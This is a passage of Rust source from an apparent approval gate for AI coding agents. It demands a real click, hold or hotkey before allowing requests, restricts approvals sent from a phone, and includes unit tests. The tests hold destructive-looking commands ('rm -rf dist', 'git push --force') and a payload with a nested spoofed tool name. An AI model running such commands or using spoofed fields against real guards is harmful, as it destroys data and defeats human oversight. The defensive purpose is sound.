            let checked = inputguard::check_and_consume(hold, since + ARMED_AFTER, anchor_rect(app, anchor));
            let checked =
                checked.map_err(|why| if why == "no_click" && unseen_press(app) { "press_again" } else { why });
            checked.inspect_err(|why| match *why {
                "too_soon" => log::line(format!("{what}: a click meant for the card before — ignored")),
                "press_again" => log::line(format!("{what}: its press wasn't seen — refused")),
                _ => log::line(format!("SUSPICIOUS: {what} without a physical click ({why}) — refused")),
            })
        }
    };
    result.map_err(|why| {
        match why {
            "too_soon" | "no_hotkey" | "hold_incomplete" | "guard_unavailable" | "terminal_only" | "press_again" => why,
            _ => "input_not_physical",
        }
        .to_string()
    })
}

/// Whether a person has just pressed the button at `anchor`, which has been there `since` then: for what a click on the
/// island starts besides an answer (checks.rs).
pub fn press_backs(app: &AppHandle, what: &str, since: Instant, anchor: Option<Anchor>) -> Result<(), String> {
    let guard = crate::current(app).input_guard;
    back_allow(app, what, since, Backing::Click { hold: Duration::ZERO, guard, anchor })
}

/// What has to stand behind an allow from the island (`answer`): a press of
/// the allow shortcut, or a click — held for `hold_ms` at HIGH and
/// `hold_critical_ms` at CRITICAL — that the click guard checks when it is on,
/// and always when it is a hold.
fn backing_for(level: Level, via: &str, settings: &crate::settings::Settings, anchor: Option<Anchor>) -> Backing {
    if via == "hotkey" {
        return Backing::Hotkey;
    }
    let held = level >= Level::High;
    let hold_ms = if level == Level::Critical { settings.hold_critical_ms } else { settings.hold_ms };
    Backing::Click {
        hold: if held { Duration::from_millis(u64::from(hold_ms)) } else { Duration::ZERO },
        guard: settings.input_guard || held,
        anchor,
    }
}

/// "Don't ask again" grants the request for the rest of the session only where
/// the rules would honour a grant for it, and never above MEDIUM.
fn grants(remember: bool, grantable: bool, level: Level) -> bool {
    remember && grantable && level <= Level::Medium
}

/// The batch row's requests one press may allow: of the first 64 ids the
/// island listed, each once, those still waiting and batchable. With them, the
/// moment the newest of them could first be seen, and the approval view's last
/// showing (`batch_since`).
fn batch_of(map: &HashMap<String, Waiting>, ids: &[String]) -> (Vec<String>, Option<Instant>, Option<Instant>) {
    // The row sits on the front card's view: shown when that card was.
    let view_shown = map.values().filter_map(|w| w.shown_at).max();
    let mut chosen: Vec<String> = Vec::new();
    let mut newest: Option<Instant> = None;
    for id in ids.iter().take(64) {
        if chosen.contains(id) {
            continue;
        }
        if let Some(w) = map.get(id).filter(|w| w.batchable()) {
            newest = newest.max(Some(w.on_screen_since()));
            chosen.push(id.clone());
        }
    }
    (chosen, newest, view_shown)
}

/// The Allow button's rectangle in the island window, logical pixels.
#[derive(Clone, Copy, Debug, PartialEq, serde::Deserialize)]
pub struct Anchor {
    pub x: f64,
    pub y: f64,
    pub w: f64,
    pub h: f64,
}

pub struct Choice<'a> {
    pub decision: &'a str,
    /// Where the Allow button was when it was pressed.
    pub anchor: Option<Anchor>,
    /// Told to Claude on a denial.
    pub message: Option<&'a str>,
    /// "Deny and stop": deny and end Claude's turn.
    pub stop: bool,
    /// Allow this exact request again for the rest of the session.
    pub remember: bool,
    /// "hotkey" when it came from a global shortcut.
    pub via: &'a str,
}

/// Called by the island's Allow / Deny controls and the global shortcuts.
pub fn answer(app: &AppHandle, request_id: &str, c: Choice) -> Result<(), String> {
    let (level, engine_level, grantable, since, shown_at, session, tool, target, resolved, kind, agent, unsandboxed) = {
        let pending = app.state::<Pending>();
        let map = pending.0.lock().unwrap();
        match map.get(request_id) {
            Some(w) => (
                w.level,
                w.engine_level,
                w.grantable,
                w.on_screen_since(),
                w.shown_at,
                w.session.clone(),
                w.tool.clone(),
                w.target.clone(),
                w.resolved.clone(),
                w.kind,
                str_of(&w.payload, "agent_name").to_string(),
                crate::rules::unsandboxed(w.payload.get("tool_input").unwrap_or(&Value::Null)),
            ),
            None => return Err("not_pending".into()),
        }
    };
    // A question or plan is allowed only with its answer (`respond`).
    if kind != "permission" && c.decision != "deny" {
        return Err("needs_answer".into());
    }
    let word = resolve(c.decision, level, engine_level, c.via, inputguard::vouches_for_holds()).map_err(|why| {
        if why == "terminal_only" {
            log::line(format!(
                "decision id={request_id} rejected: terminal_only — {level:?} needs a hold, and this platform \
                 cannot tell a program's fake click from a real one; the request waits for the terminal or a deny"
            ));
        } else {
            log::line(format!("decision id={request_id} rejected: {why}"));
        }
        why.to_string()
    })?;
    let by: &'static str = if c.via == "hotkey" { "hotkey" } else { "user" };

    // An approval must be backed by a person: a real press of the allow shortcut,
    // or a real mouse press on the island's Allow button — not SendInput, not a
    // UI Automation invoke, not a click elsewhere a moment ago. A click is fresh
    // within seconds; a hold takes its own time.
    if word == "allow" {
        // The shortcut counts only from the card's first look (`hotkey_since`).
        let since = if by == "hotkey" {
            hotkey_since(shown_at).map_err(|why| {
                log::line(format!(
                    "decision id={request_id} via the allow hotkey: the card was never on screen — not allowed"
                ));
                why.to_string()
            })?
        } else {
            since
        };
        let backing = backing_for(level, c.via, &app.state::<crate::Shared>().settings.lock().unwrap(), c.anchor);
        back_allow(app, &format!("approval id={request_id}"), since, backing)?;
    }

    let (reply, message, stops) = if word == "allow" {
        if grants(c.remember, grantable, level) {
            app.state::<SessionGrants>().grant_at(&session, &tool, &target, &resolved, unsandboxed, level);
            crate::grants_changed(app);
        }
        (json!({ "behavior": "allow" }), String::new(), false)
    } else {
        let message = c
            .message
            .map(str::trim)
            .filter(|m| !m.is_empty())
            .unwrap_or(told(DEFAULT_DENY))
            .chars()
            .take(500)
            .collect::<String>();
        // Codex and Cursor take a deny but no stop: their hooks have no way to
        // end the agent's turn. They get the plain deny (with the words, which
        // still ask the agent to stop), and the history says so.
        let stop = c.stop && agents::can_stop(&agent);
        let recorded = if c.stop && !stop {
            log::line(format!("id={request_id}: {agent} cannot be stopped through its hook — a plain deny"));
            format!("{message} ({})", agents::not_stopped(&agent))
        } else {
            message.clone()
        };
        (deny_reply(&message, stop), recorded, stop)
    };
    send_or_note(
        app,
        request_id,
        Reply::Decision(Answer { reply: reply.to_string(), stops, decision: word, by, message }),
        false,
    );
    Ok(())
}

/// An answer from the connected phone (`phone.rs`, which made sure who sent it).
/// It needs no press on this computer: no program here can make one of these.
/// What it may allow is less instead (`resolve`), and a question or a plan it
/// cannot answer at all.
pub fn answer_from_phone(app: &AppHandle, request_id: &str, allow: bool) -> Result<(), &'static str> {
    let (level, engine_level, kind) = {
        let pending = app.state::<Pending>();
        let map = pending.0.lock().unwrap();
        map.get(request_id).map(|w| (w.level, w.engine_level, w.kind)).ok_or("not_pending")?
    };
    if kind != "permission" {
        return Err("computer_only");
    }
    let asked = if allow { "allow" } else { "deny" };
    let decision =
        resolve(asked, level, engine_level, "phone", inputguard::vouches_for_holds()).inspect_err(|why| {
            log::line(format!("decision id={request_id} from the phone rejected: {why}"));
        })?;
    let (reply, message) = if decision == "allow" {
        (json!({ "behavior": "allow" }), String::new())
    } else {
        let message = told(DEFAULT_DENY).to_string();
        (deny_reply(&message, false), message)
    };
    // Said first: the agent's next event must not reach the island before this.
    let mut notice = request_notice(request_id);
    notice["decision"] = json!(decision);
    let _ = app.emit_to(WINDOW_LABEL, PHONE_EVENT, notice);
    let answer = Answer { reply: reply.to_string(), stops: false, decision, by: "phone", message };
    send(app, request_id, Reply::Decision(answer), false).then_some(()).ok_or("not_pending")
}

fn needs_a_hold(level: Level, engine_level: Level) -> bool {
    level.max(engine_level) >= Level::High
}

impl Pending {
    fn waits_for_a_hold(&self, session: &str) -> bool {
        let map = self.0.lock().unwrap();
        map.values().any(|w| w.session == session && w.kind == "permission" && needs_a_hold(w.level, w.engine_level))
    }

    /// What an agent's question, or its plan, gets for an answer from the phone. Its session is one the phone has spoken to
    /// before its agent hears of that: whatever comes of it that is HIGH or CRITICAL is asked about here.
    fn for_the_phone(&self, request_id: &str, response: Response) -> Result<Answer, &'static str> {
        let (kind, input, session, cwd) = {
            let map = self.0.lock().unwrap();
            let w = map.get(request_id).ok_or("not_pending")?;
            let input = w.payload.get("tool_input").cloned().unwrap_or(Value::Null);
            (w.kind, input, w.session.clone(), str_of(&w.payload, "cwd").to_string())
        };
        if self.waits_for_a_hold(&session) {
            return Err("computer_only");
        }
        let (reply, decision, message) = phone_reply(kind, &input, &cwd, response)?;
        crate::bounds::from_phone(&session, &cwd);
        Ok(Answer { reply: reply.to_string(), stops: false, decision, by: "phone", message })
    }
}

/// Whether a HIGH or CRITICAL request of this session waits for its answer here, by the engine's own level too. What its
/// user writes from the phone is no answer to it (`phone/work.rs`).
pub fn waits_for_a_hold(app: &AppHandle, session: &str) -> bool {
    app.state::<Pending>().waits_for_a_hold(session)
}

/// The answer to an agent's question, or what is said to its plan, from the connected phone: with *Work from your phone*
/// switched on (`phone/work.rs`, which made sure who sent it). Never to a request for leave. A plan is approved from there
/// only if nothing in it is above MEDIUM, and never brings leave to edit along.
pub fn respond_from_phone(app: &AppHandle, request_id: &str, response: Response) -> Result<(), &'static str> {
    let answer = app.state::<Pending>().for_the_phone(request_id, response).inspect_err(|why| {
        log::line(format!("answer id={request_id} from the phone rejected: {why}"));
    })?;
    let mut notice = request_notice(request_id);
    (notice["decision"], notice["answer"]) = (json!(answer.decision), json!(answer.message));
    let _ = app.emit_to(WINDOW_LABEL, PHONE_EVENT, notice);
    send(app, request_id, Reply::Decision(answer), false).then_some(()).ok_or("not_pending")
}

fn phone_reply(
    kind: &str,
    input: &Value,
    cwd: &str,
    response: Response,
) -> Result<(Value, &'static str, String), &'static str> {
    match (kind, response) {
        ("permission", _) | (_, Response::ApprovePlan { edits: true }) => Err("computer_only"),
        ("plan", Response::ApprovePlan { .. }) if !crate::phone::may_approve(input, cwd) => Err("computer_only"),
        ("plan", Response::Revise(text)) if text.trim().is_empty() => {
            let message = told(DEFAULT_DENY).to_string();
            Ok((deny_reply(&message, false), "deny", message))
        }
        (kind, response) => response_reply(kind, input, response),
    }
}

/// The line for a denial. A plain Deny — a person's, a rule's, a plan sent back
/// with a note — tells Claude why and lets it carry on; "Deny and stop" also ends
/// its turn. Both flags are always spelled out, so the relay never has to guess.
fn deny_reply(message: &str, stop: bool) -> Value {
    json!({ "behavior": "deny", "message": message, "interrupt": stop, "stop": stop })
}

/// The answer to a request a rule, a trusted project or a session grant
/// decided, and the message the history keeps with it. A deny is a plain Deny:
/// the agent reads why and carries on. Its message goes as the relay passes it
/// on (`clean_text`) — a rule's message has no length limit of its own — so
/// the history holds exactly what the agent read.
fn rule_answer(outcome: Outcome, message: Option<&str>) -> (Value, &'static str, String) {
    if outcome == Outcome::Allow {
        return (json!({ "behavior": "allow" }), "allow", String::new());
    }
    let mut message = clean_text(message.unwrap_or_default());
    if message.is_empty() {
        // Nothing of it would reach the agent (control characters alone): say
        // who denied it rather than leave that to the relay's stock words.
        message = pick("Denied by a Nobi rule.", "Nobi kuralı reddetti.").to_string();
    }
    (deny_reply(&message, false), "deny", message)
}

/// The user's answer to a question or a plan.
pub enum Response {
    /// AskUserQuestion: question text → chosen label(s), or the user's own words.
    Answers(serde_json::Map<String, Value>),
    /// ExitPlanMode: go ahead with the plan.
    ApprovePlan { edits: bool },
    /// ExitPlanMode: keep planning, with this feedback for Claude.
    Revise(String),
}

/// Longest answer, feedback or rule message passed back to the agent, in
/// characters. The relay passes a deny message on up to its own `MAX_MESSAGE`
/// (hook/src/main.rs), which must stay at least this: the history records
/// what was sent here, and the agent has to read all of it.
const MAX_ANSWER: usize = 2_000;

/// Text as the relay passes it on: control characters but the newline dropped,
/// at most `MAX_ANSWER` characters, trimmed.
fn clean_text(text: &str) -> String {
    text.chars().filter(|c| !c.is_control() || *c == '\n').take(MAX_ANSWER).collect::<String>().trim().to_string()
}

/// The question texts in an AskUserQuestion input.
fn question_texts(input: &Value) -> Vec<String> {
    input
        .get("questions")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .filter_map(|q| q.get("question").and_then(Value::as_str).map(str::to_string))
        .collect()
}

/// The JSON line for a question's or plan's answer. Answers are kept only for
/// questions that were asked, and every question must have one.
fn response_reply(
    kind: &str,
    input: &Value,
    response: Response,
) -> Result<(Value, &'static str, String), &'static str> {
    match (kind, response) {
        ("question", Response::Answers(given)) => {
            let mut answers = serde_json::Map::new();
            for q in question_texts(input) {
                let a = given.get(&q).and_then(Value::as_str).map(clean_text).unwrap_or_default();
                if a.is_empty() {
                    return Err("unanswered");
                }
                answers.insert(q, Value::String(a));
            }
            if answers.is_empty() {
                return Err("unanswered");
            }
            let summary = answers.values().filter_map(Value::as_str).collect::<Vec<_>>().join(" · ");
            let mut updated = input.clone();
            updated["answers"] = Value::Object(answers);
            Ok((json!({ "behavior": "allow", "updatedInput": updated }), "allow", summary))
        }
        ("plan", Response::ApprovePlan { .. }) => {
            Ok((json!({ "behavior": "allow", "updatedInput": input.clone() }), "allow", String::new()))
        }
        ("plan", Response::Revise(feedback)) => {
            let feedback = clean_text(&feedback);
            if feedback.is_empty() {
                return Err("unanswered");
            }
            // No interrupt: Claude reads the feedback and keeps planning.
            Ok((deny_reply(&feedback, false), "deny", feedback))
        }
        _ => Err("wrong_kind"),
    }
}

/// Answers a question or a plan from the island. Backed by a real click on the
/// island like any approval when the click guard is on.
pub fn respond(app: &AppHandle, request_id: &str, response: Response, anchor: Option<Anchor>) -> Result<(), String> {
    let edits = matches!(response, Response::ApprovePlan { edits: true });
    let (kind, input, since, session, cwd) = {
        let pending = app.state::<Pending>();
        let map = pending.0.lock().unwrap();
        match map.get(request_id) {
            Some(w) => (
                w.kind,
                w.payload.get("tool_input").cloned().unwrap_or(Value::Null),
                w.on_screen_since(),
                w.session.clone(),
                str_of(&w.payload, "cwd").to_string(),
            ),
            None => return Err("not_pending".into()),
        }
    };
    let (reply, decision, message) = response_reply(kind, &input, response).map_err(str::to_string)?;
    if decision == "allow" {
        let guard = app.state::<crate::Shared>().settings.lock().unwrap().input_guard;
        let backing = Backing::Click { hold: Duration::ZERO, guard, anchor };
        back_allow(app, &format!("answer id={request_id}"), since, backing)?;
    }
    // Before the agent hears of it: its first edit comes at once.
    if edits {
        let settings = app.state::<crate::Shared>().settings.lock().unwrap().clone();
        if let Some(folder) = rules::may_edit(&settings, &session, &cwd) {
            app.state::<SessionGrants>().let_edit(&session, &folder);
            crate::grants_changed(app);
        }
    }
    send_or_note(
        app,
        request_id,
        Reply::Decision(Answer { reply: reply.to_string(), stops: false, decision, by: "user", message }),
        false,
    );
    Ok(())
}

/// Allows, with one click, the low-risk permission requests the island listed in
/// its batch row — those of them still waiting. Low means low twice over: as
/// scored now, and as the engine scored it before any rule calmed it down.
/// Medium and above, questions, plans and file writes (the row shows a write's
/// path, not what it writes) are never part of it: they stay on their cards.
/// Returns how many were allowed.
pub fn allow_low(app: &AppHandle, anchor: Option<Anchor>, ids: &[String]) -> Result<usize, String> {
    let (chosen, newest, view_shown) = batch_of(&app.state::<Pending>().0.lock().unwrap(), ids);
    let Some(newest) = newest else { return Ok(0) };
    // One press, after the newest of them came up and while the row was shown.
    let since = batch_since(newest, view_shown).map_err(|why| {
        log::line("batch approval: the approval view was never on screen — not allowed");
        why.to_string()
    })?;
    let guard = app.state::<crate::Shared>().settings.lock().unwrap().input_guard;
    back_allow(app, "batch approval", since, Backing::Click { hold: Duration::ZERO, guard, anchor })?;
    for id in &chosen {
        let reply = json!({ "behavior": "allow" }).to_string();
        send_or_note(
            app,
            id,
            Reply::Decision(Answer { reply, stops: false, decision: "allow", by: "batch", message: String::new() }),
            false,
        );
    }
    log::line(format!("batch: allowed {} low-risk requests", chosen.len()));
    Ok(chosen.len())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn question_input() -> Value {
        json!({ "questions": [
            { "question": "Which framework?", "header": "Framework", "options": [{ "label": "React" }, { "label": "Vue" }] },
            { "question": "Tests?", "header": "Tests", "options": [{ "label": "Yes" }, { "label": "No" }], "multiSelect": true },
        ] })
    }

    /// The phone answers questions, and what it says to a plan is a yes only where the plan asks for little.
    #[test]
    fn the_phone_answers_a_question_and_approves_a_small_plan() {
        let of = |kind: &str, input: Value, response: Response| phone_reply(kind, &input, "/w/shop", response);
        let answers = |v: Value| Response::Answers(v.as_object().cloned().unwrap());
        let yes = || Response::ApprovePlan { edits: false };
        let (reply, decision, said) =
            of("question", question_input(), answers(json!({ "Which framework?": "Vue", "Tests?": "Yes" }))).unwrap();
        assert_eq!((decision, said.as_str()), ("allow", "Vue \u{b7} Yes"));
        assert_eq!(reply["updatedInput"]["answers"]["Tests?"], "Yes");
        assert_eq!(of("question", question_input(), answers(json!({ "Tests?": "Yes" }))).unwrap_err(), "unanswered");
        for response in [answers(json!({})), yes(), Response::Revise("yes, do it".into())] {
            assert_eq!(of("permission", json!({ "command": "ls" }), response).unwrap_err(), "computer_only");
        }
        assert!(of("plan", json!({ "plan": "Run `npm test`" }), yes()).is_ok());
        for plan in [
            json!({ "plan": "Run `git push --force`" }),
            json!({ "plan": "Do it", "allowedPrompts": [{ "tool": "Bash", "prompt": "push" }] }),
            json!({}),
        ] {
            assert_eq!(of("plan", plan, yes()).unwrap_err(), "computer_only");
        }
        let edits = Response::ApprovePlan { edits: true };
        assert_eq!(of("plan", json!({ "plan": "Run `npm test`" }), edits).unwrap_err(), "computer_only");
        for (text, says) in [("", told(DEFAULT_DENY)), ("use pnpm", "use pnpm")] {
            let (reply, decision, said) = of("plan", json!({ "plan": "x" }), Response::Revise(text.into())).unwrap();
            assert_eq!((decision, str_of(&reply, "behavior"), said.as_str()), ("deny", "deny", says));
        }
    }

    #[test]
    fn one_ping_does_not_wipe_out_another() {
        let pings = Pings::default();
        assert!(!pings.has("a"));
        pings.came("a".into());
        pings.came("b".into());
        assert!(pings.has("a") && pings.has("b"), "both ways were tried at once");
        (0..100).for_each(|n| pings.came(n.to_string()));
        assert!(!pings.has("a") && pings.has("99"));
        assert_eq!(pings.0.lock().unwrap().len(), Pings::MOST);
    }

    #[test]
    fn a_way_in_that_stays_shut_is_told_once_and_that_it_is_open_as_well() {
        let health = Health::default();
        for tries in 0..TOLD_FROM {
            assert!(!health.shuts(tries, Shut::Held), "{tries}: a Nobi that is just ending lets go of it");
        }
        assert_eq!((0..TOLD_FROM).map(pause).sum::<Duration>(), Duration::from_secs(3));
        assert!(!health.opens(), "nobody has heard of it, so nobody has to hear that it is over");
        assert!(health.shuts(TOLD_FROM, Shut::Held));
        assert!(!health.shuts(TOLD_FROM + 1, Shut::Held), "once");
        assert!(health.shuts(TOLD_FROM + 2, Shut::NotOurs("/x".into())), "for another reason now");
        assert!(health.opens());
        assert!(!health.opens(), "once");
    }

    #[test]
    fn a_write_says_what_becomes_of_the_file() {
        let dir = std::env::temp_dir().join(format!("nobi-fate-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("old.ts"), "one\ntwo\nthree").unwrap();
        std::fs::write(dir.join("empty.ts"), "").unwrap();
        let of = |tool: &str, file: &str| {
            let input = json!({ "file_path": file, "content": "a\nb\n" });
            tauri::async_runtime::block_on(fate_of(tool, &input, &(&*dir.to_string_lossy()).into()))
        };
        assert_eq!(of("Write", "old.ts"), Some(json!({ "lines": 2, "was": 3 })));
        assert_eq!(of("Write", "new.ts"), Some(json!({ "lines": 2, "was": null })));
        assert_eq!(of("Write", "empty.ts"), Some(json!({ "lines": 2, "was": 0 })));
        assert_eq!(of("Edit", "old.ts"), None, "an edit shows what it changes");
        assert_eq!(of("Write", "."), None, "a folder is no file to write");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// In the Claude app every call of an MCP server comes as a request: dozens a minute, once
    /// an agent uses the computer.
    #[test]
    fn a_click_in_the_claude_app_is_asked_about_only_when_there_is_something_to_ask() {
        use crate::settings::{ProjectPolicy, Settings, UserRule};
        let goes_on = |settings: &Settings, tool: &str, input: Value| {
            let request = rules::Request { tool, input: &input, cwd: "/work/app", session: "s", truncated: false };
            one_of_many(tool, &rules::evaluate(&request, settings, &SessionGrants::default()))
        };
        let plain = Settings::default();
        let click = |says: &str| json!({ "coordinate": [8, 4], "action_summary": says });
        assert!(goes_on(&plain, "mcp__computer-use__screenshot", json!({})));
        assert!(goes_on(&plain, "mcp__computer-use__left_click", click("Opens the Filters menu")));
        assert!(goes_on(&plain, "mcp__claude-in-chrome__computer", json!({ "action": "left_click", "ref": "ref_1" })));
        assert!(goes_on(&plain, "mcp__Claude_Browser__read_page", json!({})));
        // More than a click, and any other server's call, is asked as it was.
        assert!(!goes_on(&plain, "mcp__computer-use__left_click", click("Submits the form")));
        assert!(!goes_on(&plain, "mcp__computer-use__left_click", click("Sends the reply")));
        assert!(!goes_on(&plain, "mcp__computer-use__key", json!({ "text": "win+r" })));
        assert!(!goes_on(&plain, "mcp__github__get_me", json!({})));
        assert!(!goes_on(&plain, "Bash", json!({ "command": "ls" })));
        // So is what the user wants asked: by a rule, or in a strict project. A rule that calms
        // something HIGH down doesn't make it a click like any other either.
        let rule = |action: &str| UserRule {
            tool: "mcp__computer-use__*".into(),
            action: action.into(),
            ..UserRule::default()
        };
        let with = |action: &str| Settings { rules: vec![rule(action)], ..Settings::default() };
        assert!(!goes_on(&with("ask"), "mcp__computer-use__left_click", click("Opens the Filters menu")));
        assert!(!goes_on(&with("deny"), "mcp__computer-use__screenshot", json!({})));
        assert!(!goes_on(&with("low"), "mcp__computer-use__left_click", click("Sends the reply")));
        let strict = ProjectPolicy { path: "/work/app".into(), mode: "strict".into(), ..ProjectPolicy::default() };
        let strict = Settings { projects: vec![strict], ..Settings::default() };
        assert!(!goes_on(&strict, "mcp__computer-use__left_click", click("Opens the Filters menu")));
    }

    #[test]
    fn no_rule_answers_or_is_named_for_a_question_or_a_plan() {
        use crate::settings::{Settings, UserRule};
        let rule = |action: &str, pattern: &str| UserRule {
            name: format!("{action} {pattern}"),
            pattern: pattern.into(),
            action: action.into(),
            message: "no".into(),
            ..UserRule::default()
        };
        let question = json!({ "questions": [{ "question": "Should I deploy now?", "header": "H", "options": [{ "label": "Yes" }] }] });
        let plan = json!({ "plan": "1. Deploy" });
        for (tool, input, action) in [
            ("AskUserQuestion", &question, "deny"),
            ("AskUserQuestion", &question, "allow"),
            ("ExitPlanMode", &plan, "allow"),
            ("ExitPlanMode", &plan, "deny"),
        ] {
            let settings = Settings { rules: vec![rule(action, "deploy")], ..Settings::default() };
            let request = rules::Request { tool, input, cwd: "/work/app", session: "s", truncated: false };
            let mut eval = rules::evaluate(&request, &settings, &SessionGrants::default());
            assert!(eval.rule.is_some(), "{tool} {action}: the rule matches the text");
            user_only(&mut eval);
            assert_eq!(eval.outcome, Outcome::Ask, "{tool} {action}");
            assert_eq!((eval.rule, eval.by, eval.message, eval.note), (None, None, None, None), "{tool} {action}");
            assert_eq!((eval.assessment.level, eval.engine_level), (Level::Low, Level::Low));
            assert!(eval.assessment.findings.is_empty() && !eval.grantable);
        }
    }

    #[test]
    fn answers_echo_the_questions_and_cover_every_one() {
        let mut given = serde_json::Map::new();
        given.insert("Which framework?".into(), json!("React"));
        given.insert("Tests?".into(), json!("Yes, No"));
        given.insert("Not asked".into(), json!("ignored"));
        let (reply, decision, summary) =
            response_reply("question", &question_input(), Response::Answers(given)).unwrap();
        assert_eq!(decision, "allow");
        assert_eq!(reply["updatedInput"]["questions"], question_input()["questions"]);
        assert_eq!(reply["updatedInput"]["answers"]["Tests?"], "Yes, No");
        assert!(reply["updatedInput"]["answers"].get("Not asked").is_none());
        assert_eq!(summary, "React · Yes, No");

        let mut partial = serde_json::Map::new();
        partial.insert("Which framework?".into(), json!("React"));
        assert_eq!(response_reply("question", &question_input(), Response::Answers(partial)).err(), Some("unanswered"));
        let mut blank = serde_json::Map::new();
        blank.insert("Which framework?".into(), json!("  "));
        blank.insert("Tests?".into(), json!("Yes"));
        assert_eq!(response_reply("question", &question_input(), Response::Answers(blank)).err(), Some("unanswered"));
    }

    #[test]
    fn plans_are_approved_with_their_input_or_sent_back_with_feedback() {
        let input = json!({ "plan": "## Plan\n1. Do it", "planFilePath": "/p.md" });
        let (reply, decision, _) = response_reply("plan", &input, Response::ApprovePlan { edits: false }).unwrap();
        assert_eq!((decision, &reply["updatedInput"]), ("allow", &input));
        let (reply, decision, message) =
            response_reply("plan", &input, Response::Revise(" Add tests ".into())).unwrap();
        assert_eq!(decision, "deny");
        assert_eq!((&reply["interrupt"], &reply["stop"]), (&json!(false), &json!(false)));
        assert_eq!(message, "Add tests");
        assert_eq!(response_reply("plan", &input, Response::Revise("".into())).err(), Some("unanswered"));
        assert_eq!(
            response_reply("question", &input, Response::ApprovePlan { edits: false }).err(),
            Some("wrong_kind")
        );
        assert_eq!(
            response_reply("permission", &input, Response::ApprovePlan { edits: false }).err(),
            Some("wrong_kind")
        );
    }

    #[test]
    fn a_long_plan_note_is_sent_whole_up_to_what_the_relay_passes_on() {
        // The island's note box takes 2 000 characters (src/ui/views.ts).
        assert_eq!(MAX_ANSWER, 2_000);
        let input = json!({ "plan": "## Plan" });
        let note = "ş".repeat(MAX_ANSWER);
        let (reply, _, message) = response_reply("plan", &input, Response::Revise(note.clone())).unwrap();
        assert_eq!((reply["message"].as_str(), message.as_str()), (Some(note.as_str()), note.as_str()));
        let longer = "ş".repeat(MAX_ANSWER + 100);
        let (reply, _, message) = response_reply("plan", &input, Response::Revise(longer)).unwrap();
        assert_eq!(message.chars().count(), MAX_ANSWER);
        assert_eq!(reply["message"].as_str(), Some(message.as_str()), "the history keeps what was sent");
    }

    #[test]
    fn the_relay_passes_on_the_longest_message_the_app_sends() {
        // Two crates, one limit: the relay cuts a deny message at its
        // MAX_MESSAGE, and the history records what was sent from here.
        let relay = include_str!("../../hook/src/main.rs");
        let cap: usize = relay
            .lines()
            .find_map(|line| line.strip_prefix("const MAX_MESSAGE: usize = "))
            .and_then(|value| value.trim_end_matches(';').replace('_', "").parse().ok())
            .expect("the relay's MAX_MESSAGE");
        assert!(cap >= MAX_ANSWER, "the relay cuts at {cap} characters, the app sends up to {MAX_ANSWER}");
    }

    #[test]
    fn a_rule_s_deny_message_is_recorded_as_the_agent_reads_it() {
        // A rule's message has no length limit of its own.
        let long = format!("{}\u{7}", "r".repeat(MAX_ANSWER + 1_000));
        let (reply, decision, message) = rule_answer(Outcome::Deny, Some(&long));
        assert_eq!(decision, "deny");
        assert_eq!(message, "r".repeat(MAX_ANSWER));
        assert_eq!(reply, deny_reply(&message, false), "a plain deny, carrying what the history keeps");
        // Control characters go, as the relay drops them; line breaks stay.
        let (_, _, message) = rule_answer(Outcome::Deny, Some(" Use the safe script\u{7}\r\nplease "));
        assert_eq!(message, "Use the safe script\nplease");
        // Nothing of it would reach the agent: it still learns a rule said no.
        let (reply, _, message) = rule_answer(Outcome::Deny, Some("\u{7}\u{1b}"));
        assert!(!message.is_empty());
        assert_eq!(reply["message"].as_str(), Some(message.as_str()));
        // An allow carries no message.
        assert_eq!(rule_answer(Outcome::Allow, None), (json!({ "behavior": "allow" }), "allow", String::new()));
    }

    #[test]
    fn a_plain_deny_lets_claude_carry_on_and_deny_and_stop_ends_the_turn() {
        let plain = deny_reply("Use the safe script", false);
        assert_eq!(
            plain,
            json!({ "behavior": "deny", "message": "Use the safe script", "interrupt": false, "stop": false })
        );
        let stop = deny_reply("Stop here", true);
        assert_eq!(stop, json!({ "behavior": "deny", "message": "Stop here", "interrupt": true, "stop": true }));
    }

    #[test]
    fn a_held_call_gets_a_card_also_where_no_hook_answers_a_request() {
        let mut call = json!({ "hook_event_name": "PreToolUse", "agent_name": "Kimi", "nobi_agent": "Kimi",
            "tool_name": "Bash", "tool_input": { "command": "rm -r…" } });
        as_a_request(&mut call, json!({ "command": "rm -rf dist" }));
        let request = json!({ "hook_event_name": "PermissionRequest", "agent_name": "Kimi", "nobi_via": "PreToolUse",
            "tool_name": "Bash", "tool_input": { "command": "rm -rf dist" } });
        assert_eq!(call, request);
    }

    #[test]
    fn only_claudes_interactive_tools_are_questions_or_plans() {
        assert_eq!(interactive_kind("AskUserQuestion"), Some("question"));
        assert_eq!(interactive_kind("ExitPlanMode"), Some("plan"));
        assert_eq!(interactive_kind("Bash"), None);
    }

    #[test]
    fn relay_frames_must_be_terminated_and_bounded() {
        let runtime = tokio::runtime::Builder::new_current_thread().build().unwrap();
        runtime.block_on(async {
            assert_eq!(read_frame(&mut &b"{}\nignored"[..]).await, Some(Frame::Line(b"{}".to_vec())));
            assert!(read_frame(&mut &b"{}"[..]).await.is_none());
            let mut limit = vec![b'x'; MAX_PAYLOAD];
            limit.push(b'\n');
            assert!(matches!(read_frame(&mut limit.as_slice()).await, Some(Frame::Line(l)) if l.len() == MAX_PAYLOAD));
            // One byte over: refused, but what arrived is kept to say what it was.
            limit.insert(0, b'x');
            match read_frame(&mut limit.as_slice()).await {
                Some(Frame::TooLong(start)) => assert!(!start.is_empty() && start.len() <= MAX_PAYLOAD),
                other => panic!("expected TooLong, got {:?}", other.map(|_| "a line")),
            }
        });
    }

    #[test]
    fn an_oversized_request_still_says_what_it_was() {
        // Claude Code's own key order, cut in the middle of the tool's input.
        let mut cut = br#"{"session_id":"s1","cwd":"C:\\Users\\dev\\proj","hook_event_name":"PermissionRequest","tool_name":"MultiEdit","tool_input":{"tool_name":"spoof","cwd":"/elsewhere","edits":[{"old_string":"aaa"#.to_vec();
        cut.extend(std::iter::repeat_n(b'a', 1000));
        let f = top_level_strings(&cut, &["hook_event_name", "session_id", "cwd", "tool_name"]);
        assert_eq!(f.get("hook_event_name").map(String::as_str), Some("PermissionRequest"));
        assert_eq!(f.get("session_id").map(String::as_str), Some("s1"));
        assert_eq!(f.get("cwd").map(String::as_str), Some(r"C:\Users\dev\proj"));
        assert_eq!(f.get("tool_name").map(String::as_str), Some("MultiEdit"), "never the nested one");
        // Sorted keys put the tool's name after its (huge) input: it is then
        // simply not known, never taken from inside the input.
        let sorted =
